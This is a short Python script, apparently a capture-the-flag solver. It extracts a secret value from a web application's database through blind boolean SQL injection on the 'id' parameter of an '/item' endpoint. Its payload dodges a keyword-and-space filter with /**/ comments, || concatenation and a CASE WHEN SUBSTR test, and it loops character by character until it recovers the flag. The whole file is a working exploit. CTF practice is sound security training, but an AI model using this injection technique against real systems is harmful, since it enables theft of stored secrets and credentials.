#!/usr/bin/env python3
import os, re, sys, urllib.request, urllib.parse, string

HERE = os.path.dirname(os.path.abspath(__file__))
target = os.environ.get('TARGET','http://100.74.189.55:31003')

def check(payload):
    url = target + '/item?id=' + urllib.parse.quote(payload, safe='')
    try:
        r = urllib.request.urlopen(url, timeout=10)
        body = r.read().decode(errors='ignore')
    except urllib.error.HTTPError as e:
        body = e.read().decode(errors='ignore')
    return 'Buku Tulis' in body

charset = string.ascii_lowercase + string.digits + '_{}'
flag = ''
for pos in range(1, 60):
    found = False
    for ch in charset:
        # no spaces, no and/or/union/--/#
        payload = f"1'||CASE/**/WHEN(SUBSTR((SELECT/**/value/**/FROM/**/secrets/**/LIMIT/**/1),{pos},1)='{ch}')THEN''/**/ELSE'xxxx'END||'"
        if check(payload):
            flag += ch
            found = True
            break
    if not found:
        break
    if flag.endswith('}'):
        break

print(flag)
if not flag.startswith('flag{'):
    sys.exit(1)
